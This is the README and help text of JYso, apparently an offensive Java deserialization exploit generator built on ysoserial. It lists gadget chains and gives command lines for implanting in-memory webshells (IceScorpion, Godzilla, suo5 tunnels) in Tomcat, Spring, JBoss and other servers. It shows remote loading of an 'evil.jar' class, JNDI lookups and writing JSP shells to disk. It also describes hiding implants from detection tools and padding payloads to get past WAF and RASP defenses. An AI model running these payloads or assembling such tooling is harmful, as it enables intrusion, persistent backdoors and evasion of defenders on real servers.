[root]#~  Usage: java -jar JYso-[version].jar -yso 1 -g [payload] -p '[command]' [options]
[root]#~  Available payload types:
log4j:WARN No appenders could be found for logger (org.reflections.Reflections).
log4j:WARN Please initialize the log4j system properly.
log4j:WARN See http://logging.apache.org/log4j/1.2/faq.html#noconfig for more info.
     Payload                                     Authors                                Dependencies
     -------                                     -------                                ------------
     AspectJWeaver                               @Jang                                  aspectjweaver:1.9.2, commons-collections:3.2.2
     AspectJWeaver2                                                                     aspectjweaver:1.9.2, commons-collections:3.2.2
     BeanShell1                                  @pwntester, @cschneider4711            bsh:2.0b5
     BeanShell20b4                                                                      bsh:2.0b4
     C3P0                                        @mbechler                              c3p0:0.9.5.2, mchange-commons-java:0.2.11
     C3P02                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35
     C3P03                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, groovy:2.3.9
     C3P04                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, snakeyaml:1.30
     C3P092                                      @mbechler                              c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8, mchange-commons-java:0.2.11
     Click1                                      @artsploit                             click-nodeps:2.3.0, javax.servlet-api:3.1.0
     Clojure                                     @JackOfMostTrades                      clojure:1.8.0
     CommonsBeanutils1                           @frohoff                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2
     CommonsBeanutils1183NOCC                                                           commons-beanutils:1.8.3
     CommonsBeanutils2                                                                  commons-beanutils:1.9.2
     CommonsBeanutils2183NOCC                                                           commons-beanutils:1.8.3, commons-logging:1.2
     CommonsBeanutils3                                                                  commons-beanutils:1.9.2, commons-collections:3.1
     CommonsBeanutils3183                                                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2
     CommonsBeanutils4                                                                  commons-beanutils:1.9.2, commons-collections:3.1
     CommonsBeanutilsAttrCompare                 @水滴                                    commons-beanutils:1.9.2
     CommonsBeanutilsAttrCompare183              @SummerSec                             commons-beanutils:1.8.3
     CommonsBeanutilsObjectToStringComparator    @水滴                                    commons-beanutils:1.9.2, commons-lang3:3.10
     CommonsBeanutilsObjectToStringComparator183 @SummerSec                             commons-beanutils:1.8.3, commons-lang3:3.10
     CommonsBeanutilsPropertySource              @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1
     CommonsBeanutilsPropertySource183           @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1
     CommonsCollections1                         @frohoff                               commons-collections:3.1
     CommonsCollections10                                                               commons-collections:3.2.1
     CommonsCollections11
     CommonsCollections2                         @frohoff                               commons-collections4:4.0
     CommonsCollections3                         @frohoff                               commons-collections:3.1
     CommonsCollections4                         @frohoff                               commons-collections4:4.0
     CommonsCollections5                         @matthias_kaiser, @jasinner            commons-collections:3.1
     CommonsCollections6                         @matthias_kaiser                       commons-collections:3.1
     CommonsCollections6Lite                     @matthias_kaiser                       commons-collections:3.1
     CommonsCollections7                         @scristalli, @hanyrax, @EdoardoVignati commons-collections:3.1
     CommonsCollections8                         @navalorenzo                           commons-collections4:4.0
     CommonsCollections9                                                                commons-collections:3.2.1
     CommonsCollectionsK1                        @KORLR                                 commons-collections:<=3.2.1
     CommonsCollectionsK2                        @KORLR                                 commons-collections4:4.0
     FileUpload1                                 @mbechler                              commons-fileupload:1.3.1, commons-io:2.4
     Groovy1                                     @frohoff                               groovy:2.3.9
     Hibernate1                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1
     Hibernate2                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1
     JBossInterceptors1                          @matthias_kaiser                       javassist:3.12.1.GA, jboss-interceptor-core:2.0.0.Final, cdi-api:1.0-SP1, javax.interceptor-api:3.1, jboss-interceptor-spi:2.0.0.Final, slf4j-api:1.7.21
     JRE8u20                                     @frohoff
     JRE8u20_2
     JRMPClient                                  @mbechler
     JRMPClient_Activator                        @mbechler
     JRMPClient_Obj                              @mbechler
     JRMPListener                                @mbechler
     JSON1                                       @mbechler                              json-lib:jar:jdk15:2.4, spring-aop:4.1.4.RELEASE, aopalliance:1.0, commons-logging:1.2, commons-lang:2.6, ezmorph:1.0.6, commons-beanutils:1.9.2, spring-core:4.1.4.RELEASE, commons-collections:3.1
     JavassistWeld1                              @matthias_kaiser                       javassist:3.12.1.GA, weld-core:1.1.33.Final, cdi-api:1.0-SP1, javax.interceptor-api:3.1, jboss-interceptor-spi:2.0.0.Final, slf4j-api:1.7.21
     Jdk7u21                                     @frohoff
     Jdk7u21variant                              @potats0
     Jython1                                     @pwntester, @cschneider4711            jython-standalone:2.5.2
     MozillaRhino1                               @matthias_kaiser                       js:1.7R2
     MozillaRhino2                               @_tint0                                js:1.7R2
     Myfaces1                                    @mbechler
     Myfaces2                                    @mbechler                              myfaces-impl:2.2.9, myfaces-api:2.2.9, apache-el:8.0.27, javax.servlet-api:3.1.0, mockito-core:1.10.19, hamcrest-core:1.1, objenesis:2.1
     ROME                                        @mbechler                              rome:1.0
     ROME2                                                                              rome:1.0
     ROME3                                       @Firebasky                             rome:1.0
     SignedObject
     Spring1                                     @frohoff                               spring-core:4.1.4.RELEASE, spring-beans:4.1.4.RELEASE
     Spring2                                     @mbechler                              spring-core:4.1.4.RELEASE, spring-aop:4.1.4.RELEASE, aopalliance:1.0, commons-logging:1.2
     Spring3                                                                            spring-tx:5.2.3.RELEASE, spring-context:5.2.3.RELEASE, javax.transaction-api:1.2
     URLDNS                                      @gebl
     Vaadin1                                     @kai_ullrich                           vaadin-server:7.7.14, vaadin-shared:7.7.14
     Wicket1                                     @jacob-baines                          wicket-util:6.23.0, slf4j-api:1.6.4


usage: JYso-[version].jar [-ch <arg>] [-dcfp <arg>] [-dl <arg>] [-dt <arg>] [-et] [-f <arg>] [-g <arg>] [-gen] [-gzk <arg>]
       [-h] [-hk <arg>] [-ht <arg>] [-hv <arg>] [-i] [-j] [-mcl] [-n <arg>] [-ncs] [-o] [-p <arg>] [-pw <arg>] [-u <arg>]
       
 -g,--gadget <arg>                           Java deserialization gadget
 -p,--parameters <arg>                       Gadget parameters
 -u,--url <arg>                              MemoryShell binding url pattern,default [/version.txt]
 -pw,--password <arg>                        Behinder or Godzilla password,default [p@ssw0rd]
 -gzk,--godzilla-key <arg>                   Godzilla key,default [key]
 -hk,--header-key <arg>                      MemoryShell Header Check,Request Header Key,default [Referer]
 -hv,--header-value <arg>                    MemoryShell Header Check,Request Header Value,default [https://nu1r.cn/]
 -ch,--cmd-header <arg>                      Request Header which pass the command to Execute,default [X-Token-Data]
 -h,--hide-mem-shell                         Hide memory shell from detection tools (type 2 only support SpringControllerMS)
 -ht,--hide-type <arg>                       Hide memory shell,type 1:write /jre/lib/charsets.jar 2:write /jre/classes/
 -f,--file <arg>                             Write Output into FileOutputStream (Specified FileName)
 -gen,--gen-mem-shell                        Write Memory Shell Class to File
 -i,--inherit                                Make payload inherit AbstractTranslet or not (Lower JDK like 1.6 should inherit)
 -j,--jboss                                  Using JBossObjectInputStream/ObjectOutputStream
 -mcl,--mozilla-class-loader                 Using org.mozilla.javascript.DefiningClassLoader in TransformerUtil
 -n,--gen-mem-shell-name <arg>               Memory Shell Class File Name
 -ncs,--no-com-sun                           Force Using org.apache.XXX.TemplatesImpl instead of com.sun.org.apache.XXX.TemplatesImpl
 -o,--obscure                                Using reflection to bypass RASP
 -dcfp,--define-class-from-parameter <arg>   Customize parameter name when using DefineClassFromParameter
 -dt,--dirty-type <arg>                      Using dirty data to bypass WAF，type: 1:Random Hashable Collections/2:LinkedList Nesting/3:TC_RESET in Serialized Data
 -dl,--dirty-length <arg>                    Length of dirty data when using type 1 or 3/Counts of Nesting loops when using type 2
 -et,--encrypted-transcoder                  Encode By EncryptedTranscoder

Recommended Usage: -g [payload] -p '[command]' -dt 1 -dl 50000 -o -i
If you want your payload being extremely short，you could just use:
java -jar JYso-[version].jar -yso 1 -g [payload] -p '[command]'
```

## 2.1 Utilization

In the original version of the exploit, for the use of TemplatesImpl, only a single `java.lang.Runtime.getRuntime().exec()` to execute arbitrary commands are used; for the use of ChainedTransformer, only a chain Runtime exec is used.
Runtime.getRuntime(.exec()) to execute arbitrary commands; for the use of ChainedTransformer, there is only one Runtime exec in the chain, which is too limited and single in the exploitation of vulnerabilities. Therefore, this project expands different exploitation methods based on the original project for choosing according to the situation in the real-world environment.

## 2.2 Against TemplatesImpl

The original version only uses the command execution method of Runtime, but this project extends it deeply and implements a variety of memory horse functions.

## 2.3 Extended Attacks - Memory Horses and Showbacks

If you want to use these chains to attack, the project has built in some advanced extensions, the commands all start with `EX-`, including the memory horse, command display, etc. The details are as follows:

Command `EX-AllEcho`: DFS looks for Request command execution echo:

- Command `EX-AllEcho`: DFS Find Request Command Execution Showback.
- Command `EX-TomcatEcho`: Tomcat command execution echo.
- Command `EX-SpringEcho`: Spring command execution displayback.
- Command `EX-JbossEcho`: Jboss command execution display back.
- Command `EX-jettyEcho`: Jetty command execution display back.
- Command `EX-LinuxEcho1`: Linux command execution echo
- Command `EX-LinuxEcho2`: Linux command execution echo
- Command `EX-resinEcho`: Resin command execution echo
- Command `EX-weblogicEcho`: Weblogic command execution display back.
- Command `EX-WindowsEcho`: Windows command execution display back.

Solve the problem of long Shiro Header header:

- Command `EX-DefineClassFromParameter`: Get the value of the specified parameter from the request for class loading.

Memory Horse:

- The command `EX-MS-SpringInterceptorMS-... `: Inserts a Spring Interceptor-type memory horse into the system.
- Command `EX-MS-SpringControllerMS-... Command `EX-MS-SpringControllerMS-...': Implant a Spring Controller type memory horse into the system.
- Command `EX-MS-SpringWebfluxMS-... Command `EX-MS-SpringWebfluxMS-...'`: Implant Spring WebFilter type memory horse into the system (only gz and cmd are supported).
- Command `EX-MS-TSMSFromJMXF`: implant a Tomcat Filter-type memory horse into the system using JMX MBeans.
- Command `EX-MS-TSMSFromJMXS-... Command `EX-MS-TSMSFromJMXS-...': Implant a Tomcat Servlet-type memory horse into the system using JMX MBeans.
- Command `EX-MS-TLMSFromJMXLi-...': Implant a Tomcat Servlet-type memory horse into the system using JMX MBeans. Command `EX-MS-TLMSFromJMXLi-...': Implant a Tomcat Listener-type memory horse into the system using JMX MBeans.
- Command `EX-MS-JFMSFromJMXF-... Command `EX-MS-JFMSFromJMXF-...': Implant a Jetty Filter-type memory horse into the system using JMX MBeans.
- Command `EX-MS-JFMSFromJMXS-... Command `EX-MS-JFMSFromJMXS-...': Implant a Jetty Servlet-type memory horse into the system using JMX MBeans.
- Command `EX-MS-TFMSFromRequestF-...': Implant a Jetty Servlet-type memory horse into the system using JMX MBeans. Command `EX-MS-TFMSFromRequestF-...': implant a Tomcat Filter-type memory horse into the system by searching for Requests in thread groups.
- The command `EX-MS-TFMSFromRequestS-...': implants a Tomcat Filter-type memory horse into the system by searching for a Request in a thread group. Command `EX-MS-TSMSFromRequestS-...': implant a Tomcat Servlet-type memory horse into the system by searching for Requests in a thread group.
- The command `EX-MS-TFMSFromThreadF-...': implant a Tomcat Servlet-type memory horse into the system by looking for Requests in a thread group. `: Implant a Tomcat Filter-type memory horse into the system by obtaining the specified context from the thread class loader.
- Command `EX-MS-TFMSFromThreadLi-... Command `EX-MS-TFMSFromThreadLi-...': Implant a Tomcat Listener-type memory horse into the system by obtaining the specified context from the thread class loader.
- Command `EX-MS-TFMSFromThreadS-... Command `EX-MS-TFMSFromThreadS-...': Implant a Tomcat Servlet-type memory horse into the system by obtaining the specified context from a threaded class loader.
- Command `EX-MS-JBFMSFromContextF-... Command `EX-MS-JBFMSFromContextF-...`: Implant a JBoss/Wildfly Filter-type memory horse into the system from a global context.
- Command `EX-MS-JBFMSFromContextS-... Command `EX-MS-JBFMSFromContextS-...': Implant a JBoss/Wildfly Servlet-type memory horse into the system from a global context.
- Command `EX-MS-RFMSFromThreadF-... Command `EX-MS-RFMSFromThreadF-...': Implant Resin Filter-type memory horse into the system from the thread class loader in the specified context.
- Command `EX-MS-RFMSFromThreadS-... Command `EX-MS-RFMSFromThreadS-...': Get Resin Servlet-type in-memory horse implantation in a specified context via thread class loader.
- Command `EX-MS-WSFMSFromThread-... Command `EX-MS-WSFMSFromThread-...': Get Websphere Filter-type in-memory horse implantation in the specified context via a threaded class loader.
- Command `EX-MS-RMIBindTemplate-... `: RMI-based memory horse

Currently, the supported types of direct memory horses include Tomcat, Jetty, JBoss/Wildfly, Websphere, Resin, and Spring.

And you can specify the type of memory horse by keywords, such as IceScorpion Memory Horse, Godzilla Base64 Memory Horse, Godzilla RAW Memory Horse, CMD Command Recall Horse, etc. Examples of usage are as follows:

- `EX-MS-TSMSFromThread-bx`: `IceScorpion` Logical Memory Horse
- `EX-MS-TSMSFromThread-gz`: `Godzilla` Base64 logical memory horse
- `EX-MS-TSMSFromThread-gzraw`: `Godzilla` RAW Logical Memory Horse
- `EX-MS-TSMSFromThread-cmd`: `CMD` command-return memory horse
- `EX-MS-TSMSFromThread-suo5`: `suo5` suo5 tunnel horse

In addition, this project currently supports Tocmat WebSocket, Upgrade and Executor commands to execute the memory horse, and has not yet been extended to multiple types (because the relevant tools do not support it, and it needs to be magically altered), and examples of how to use it are as follows:

- `EX-MS-TWSMSFromThread` : `CMD` command to display WebSocket memory horse.
- `EX-MS-TEXMSFromThread` : `CMD` command to show Executor memory horse.
- `EX-MS-TUGMSFromJMXuP` : `CMD` command reveals Upgrade memory horse.
- `EX-cmsMSBYNC`: WebSocket horse that bypasses Nginx, CDN proxy restrictions, path `/x`.
- `EX-proxyMSBYNC`: WebSocket horse that bypasses Nginx and CDN proxy restrictions, path `/x`.
- `EX-WsResin`: WebSocket horse adapted to Resin, with `Upgrade: websocket` in the request header.
- `EX-MsTSJser`: WebSocket horse adapted for Tomcat, Spring, Jetty, path `/cmd`.
- `EX-MsTSJproxy`: WebSocket horse adapted for Tomcat, Spring, Jetty, path `/proxy`.
- `EX-WsWeblogic`: WebSocket horse adapted for Weblogic, path `/path`.
- `EX-WsWebsphereProxy`: WebSocket horse adapted for Websphere, path `/path`.

For some unconventional environments, this project also provides a Java native RMI memory horse and command echo method, by binding a malicious class to the RMI registry, it can be invoked at any time to execute the command and display it back, the use of the following example:

- `EX-MS-RMIBindTemplate-1100-qi4l`: `CMD` command to reveal RMI memory horse.

Agent-type memory horse without file landing, by modifying the byte code of key system classes, implanting memory horse, without any file landing, the whole operation in the memory, which can bypass a variety of protection and detection, using `EX-Agent-Lin/Win-Filter/Servlet-bx/gzraw/gz/cmd`, at present, distinguishing between Win/Lin Operating system, and supports Servlet, Tomcat Filter type memory horse, will continue to update some Hook points, the way to use for example:

- `EX-Agent-Lin-Filter-bx`: IceScorpion Agent-type memory horse that modifies the bytecode of Tomcat Filter on Linux systems.

All the memory horses supported by this tool are tested to work, but the actual limitations of the middleware version, for memory horse related tests, you can refer to the project [https://github.com/su18/MemoryShell](https://github.com/su18/MemoryShell)

## 2.4 For ChainedTransformer

- CommonsCollections1
- CommonsCollections5
- CommonsCollections6
- CommonsCollectionsK3
- CommonsCollectionsK4
- CommonsCollections7
- CommonsCollectionsK5
- CommonsCollections9

This project extends it to utilize it in a variety of ways other than Runtime execution commands, as follows:

- TS : Thread Sleep - Checks for deserialization vulnerabilities by means of `Thread.sleep()`, using the command: `TS-10`.
- RC : Remote Call - Calls a remote malicious class and initializes it by means of `URLClassLoader.loadClass()`.
  to call a remote malicious class and initialize it, using the command `RC-http://xxxx.com/evil.jar#EvilClass
- WF : Write File - Write to a file via `FileOutputStream.write()`, use command: `WF-/tmp/shell#d2hvYW1p`.
- PB : ProcessBuilder executes system commands via `ProcessBuilder.start()`, using the command `PB-lin-d2hvYW1p` / `PB-win-d2hvYW1p`.
  Execute commands on different operating systems
- SE : ScriptEngine - parse JS code to call Runtime by `ScriptEngineManager.getEngineByName('js').eval()` to execute commands, use command `PB-lin-d2hvYW1p` / `PB-win-d2hvYW1p` to execute commands on different OS.
  Execute commands with the command `SE-d2hvYW1`.
- DL : DNS LOG - triggers DNS resolution via `InetAddress.getAllByName()`, use command `DL-xxxdnslog.cn`.
- HL : HTTP LOG - Trigger HTTP LOG via `URL.getContent()`, use command `HL-http://xxx.com`.
- BC : BCEL Classloader - triggers an HTTP LOG via `. .bcel... .ClassLoader.loadClass().newInstance()` to load the BCEL
  Class bytecode with the command `BC-$BCEL$xxx`, or you can use `BC-EX-TomcatEcho` or `BC-LF-/tmp/aaa.class` to perform advanced functions.
- JD : JNDI Lookup - Trigger JNDI injection via `InitialContext.lookup()` with the command `JD-ldap://xxx/xx`.
- Other: Normal Command Execution - Execute system commands via `Runtime.getRuntime().exec()`, using the command `whoami`.

It is important to note that when using PB to execute system commands, WF to write the contents of a file, or SE to execute commands, in order to prevent parameter passing errors, it is necessary to <font color="purple">use the following command for the incoming commands
base64 encoding</font>.

In addition to the above, the project also supports `EX-` writing by executing JS through ScriptEngineManager, which means that the ChainedTransformer utilization can also be typed into memory or display back.

**Example of command execution**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==
```

**DNSLOG example**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p 'DL-xxx.org'
```

**Example of parsing JS code by a scripting engine**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p 'SE-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA=='
```

**Example file write**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p 'WF-/tmp/1.jsp#PCVAcGFnZSBwYWdlR.....'
```

**Trigger JNDI query injection example**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p 'JD-ldap://127.0.0.1:1389/Basic/Command/Base64/ b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA=='
```

**Example of common command execution**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections1 -p 'open -a Calculator.app'
```

### 2.4.1 Arbitrary custom code

If you don't want to use the malicious logic provided in this project, and you don't want to execute commands, you can do it in the form of custom code, which will be passed to the target server via the ClassLoader

[//]: # (to be loaded and instantiated. The command starts with `LF-` followed by the absolute path to the file that specifies the custom class bytecode, and the program tries to reduce the size of the class bytecode automatically).

Example:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsCollections3 -p LF-/tmp/evil.class
```

### 2.4.2 Normal command execution

Finally, there is the ordinary command execution, which is done by directly typing the command to be executed.

**Example of normal command execution**:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsBeanutils2 -p 'open -a Calculator.app'
```

### 2.4.3 URLDNS Probing Target Classes

To address the state where there is a deserialization exploit point but no chain available, this project provides the ability to detect the target class based on URLDNS. This chain will determine the system environment and dependency version based on the existence of different classes in the target environment, which mainly includes the contents in the following table:

| DNSLOG 关键字                               | 对应链                  | 关键类                                                       | 备注                                                         |
| ------------------------------------------- | ----------------------- | ------------------------------------------------------------ | ------------------------------------------------------------ |
| cc31or321<br />cc322                        | CommonsCollections13567 | org.apache.commons.collections.functors.ChainedTransformer<br />org.apache.commons.collections.ExtendedProperties$1 | CommonsCollections1/3/5/6/7<br />需要<=3.2.1版本             |
| cc40<br />cc41                              | CommonsCollections24    | org.apache.commons.collections4.functors.ChainedTransformer<br />org.apache.commons.collections4.FluentIterable | CommonsCollections2/4链<br />需要4-4.0版本                   |
| cb17<br />cb18x<br />cb19x                  | CommonsBeanutils2       | org.apache.commons.beanutils.MappedPropertyDescriptor\$1<br />org.apache.commons.beanutils.DynaBeanMapDecorator\$MapEntry<br />org.apache.commons.beanutils.BeanIntrospectionData | 1.7x-1.8x为-3490850999041592962<br />1.9x为-2044202215314119608 |
| c3p092x<br />c3p095x                        | C3P0                    | com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase<br />com.mchange.v2.c3p0.test.AlwaysFailDataSource | 0.9.2pre2-0.9.5pre8为7387108436934414104<br />0.9.5pre9-0.9.5.5为7387108436934414104 |
| ajw                                         | AspectJWeaver           | org.aspectj.weaver.tools.cache.SimpleCache                   | AspectJWeaver,需要cc31                                       |
| bsh20b4<br />bsh20b5<br />bsh20b6           | bsh                     | bsh.CollectionManager\$1<br />bsh.engine.BshScriptEngine<br />bsh.collection.CollectionIterator\$1 | 2.0b4为4949939576606791809<br />2.0b5为4041428789013517368<br />2.0.b6无法反序列化 |
| groovy1702311<br />groovy24x<br />groovy244 | Groovy                  | org.codehaus.groovy.reflection.ClassInfo\$ClassInfoSet<br />groovy.lang.Tuple2<br />org.codehaus.groovy.runtime.dgm\$1170 | 2.4.x为-8137949907733646644<br />2.3.x为1228988487386910280  |
| becl                                        | Becl                    | com.sun.org.apache.bcel.internal.util.ClassLoader            | JDK<8u251                                                    |
| Jdk7u21                                     | Jdk7u21                 | com.sun.corba.se.impl.orbutil.ORBClassLoader                 | JDK<=7u21                                                    |
| JRE8u20                                     | JRE8u20                 | javax.swing.plaf.metal.MetalFileChooserUI\$DirectoryComboBoxModel\$1 | 7u25<=JDK<=8u20<br />这个检测不完美,8u25版本以及JDK<=7u21会误报<br />可综合Jdk7u21来看 |
| linux<br />windows                          | winlinux                | sun.awt.X11.AwtGraphicsConfigData<br />sun.awt.windows.WButtonPeer | windows/linux版本判断                                        |
|                                             | all                     |                                                              | 全部检测                                                     |

This project refers to kezibei's URLDNS project, in reality, there may be several situations that cause problems:

- The deserialization process encounters a blacklist, which may cause the dnslog of the following classes not to come out;
- The deserialization process may not work due to various errors in the deserialization process.

Therefore, we still provide three detection methods: all/common/specified class:

- all: detect all classes;
- common: detect CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux which are not always in the blacklist;
- Specify class: use the keyword CommonsCollections24:xxxx.dns.log in the corresponding chain.

Example: ``all:xxxxxx.dns.log``

```shell
java -jar JYso-[version].jar -yso 1 -g URLDNS -p 'all:xxxxxx.dns.log'
```

### 2.4.4 Other Utilization Chain Expansions

For BeanShell1 and Clojure, there are two leaky exploits based on scripting language parsing.

This project extends these two chains of utilization with a variety of other methods besides Runtime execution commands, as follows:

- TS : Thread Sleep - Checks for deserialization vulnerabilities by means of `Thread.sleep()`, using the command `TS-10`.
- RC : Remote Call - Calls a remote malicious class and initializes it by means of `URLClassLoader.loadClass()`, using the command `RC-http://xxxx.com/evil.jar#EvilClass`.
- WF : Write File - Write to a file via `FileOutputStream.write()`, use command: `WF-/tmp/shell#123`.
- Other : Normal Command Execution - executes system commands via `ProcessBuilder().start()`, using the command `whoami`.

Similar to the previous extensions, I won't put screenshots here either.

For BeanShell1, there is also support for echoing or memory horse typing by executing JS through the ScriptEngineManager. This is done in the same way as above: `EX-`.

### 2.4.5 MSF/CS uplinks

Use MSF on-line payload with remote Jar package call to complete MSF on-line, and then transfer to CS.

## 2.5 Using Memory Horses

For the various memory horses that are typed into the project with a single keystroke, a generic way of utilizing them is provided here.

### 2.5.1 Command execution and backdoor classes

For implanted memory horses and malicious logic, firstly, in order to hide the memory horse, the logic makes a judgment call and needs to add `Referer: https://su18.org/ ` to the request header, and secondly, executes different logic:
The header and value of this checksum can be customized and specified with `-hk "Referer" -hv "https://su18.org/"`.

1. In case of <font color="orange">CMD</font> memory horse, the program will read the command to be executed from `X-Token-Data` and display the result back, this header can be specified by `-ch "testecho"`.

2. In case of <font color="orange">IceScorpion Shell</font> memory horse, you can use IceScorpion client to manage the connection with password `p@ssw0rd`, which can be specified by `-pw "1qaz@WSX"`.

3. If it is a <font color="orange">Godzilla shell</font> memory horse, you can use the Godzilla client for connection management. The pass value is set to `p@ssw0rd` and the key is set to `key` , Godzilla memory horse supports both RAW and Base64, which can be specified through `-pw "1qaz@WSX" -gzk "evilkey"`.

4. If it is a <font color="orange"> suo5 </font> memory horse, a suo5 tunnel will be created directly, which can be connected directly by the suo5 client. suo5 currently supports authentication of custom headers. Right, you can specify it through the parameters `-hk "User-Agent" -hv "aaaawww"` when generating. You can connect normally as follows:

   Configure in configuration.

   Project address: [https://github.com/zema1/suo5](https://github.com/zema1/suo5). This project is still being actively updated, and relevant codes will be updated from time to time to support related functions.

5. If it is a <font color="orange"> WebSocket </font> memory horse, you can use the WebSocket client to link. The path is `/version.txt`, and you can use `-u "/aaa"` to specify.

6. If it is a <font color="orange"> Tomcat Executor </font> memory horse, the program will read the command to be executed from `X-Token-Data` in the Header and store the execution result in the Header `Server -token` performs Base64encode echo and can be specified using `-ch "testecho"`.

7. If it is <font color="orange"> Tomcat Upgrade </font> memory horse, you need to specify `Connection: Upgrade` and `Upgrade: version.txt`, and the program will get the `X-Token-Data` in the Header Read the command to be executed and put the result back into the response for echo. You can use `-u "/aaa" -ch "testecho"` to specify.

### 2.5.2 Echo class

The echo of the Echo class is based on finding the request with the specified Header header in the thread group, executing the command and echoing it.

When using, add `X-Token-Data` to the Header, its value is the command to be executed, and the command execution result will be echoed in the response.

### 2.5.3 RMI memory horse

For RMIBindTemplate
Start the registration center on the specified port on the target server (if not), and bind the malicious backdoor class to it, in conjunction with `exploit.org.qi.ysuserial.RMIBindExploit`
Perform command execution

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdowniShot_2022-08-12_18.19.48.png)

## 2.6 Defense bypass

This part does not involve usage methods, but simply describes the bypass methods used in the project for everyone to understand.

## 2.7 Traffic level

For Ice Scorpion and Godzilla, they have many features that can be extracted in the traffic and Java layers. There is no way to control them here. You need to modify them by yourself. In fact, it is not difficult. This project removes some similar features that everyone has implemented.

In some cases, the WAF at the traffic layer will match keywords and key features when parsing traffic packets, such as deserializing the package names and class names of some key classes that appear in the traffic packets, but the traffic equipment is limited. Due to performance impact, request packets will not be parsed unlimitedly, which may affect actual business, so there will generally be a "time" for parsing.
A threshold on `length` above which the check will be abandoned.

Therefore, this project has added the function of adding dirty data to deserialized data to bypass the WAF at the traffic level. When generating deserialized data, specify the -dt parameter to generate encapsulated data with random dirty data according to different types. Deserialized packet of characters.

For example:

```shell
java -jar JYso-[version].jar -yso 1 -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -dt 1 -dl 50000
```

Can generate serialized data padded with 50,000 dirty characters

## 2.8 RASP level

For Runtime, URLClassLoader, etc. that are commonly used for vulnerability execution, many RASPs have hooks, which may be intercepted during attacks. Here I used some techniques such as reflective calling native methods to try RASP
The specific technical implementation of defense will not be detailed. Interested friends can decompile the jar package to view the relevant code. You can use the -o parameter to specify techniques to bypass RASP.

Dynamic generation of obfuscated class names is currently supported without any `qi4l` keyword.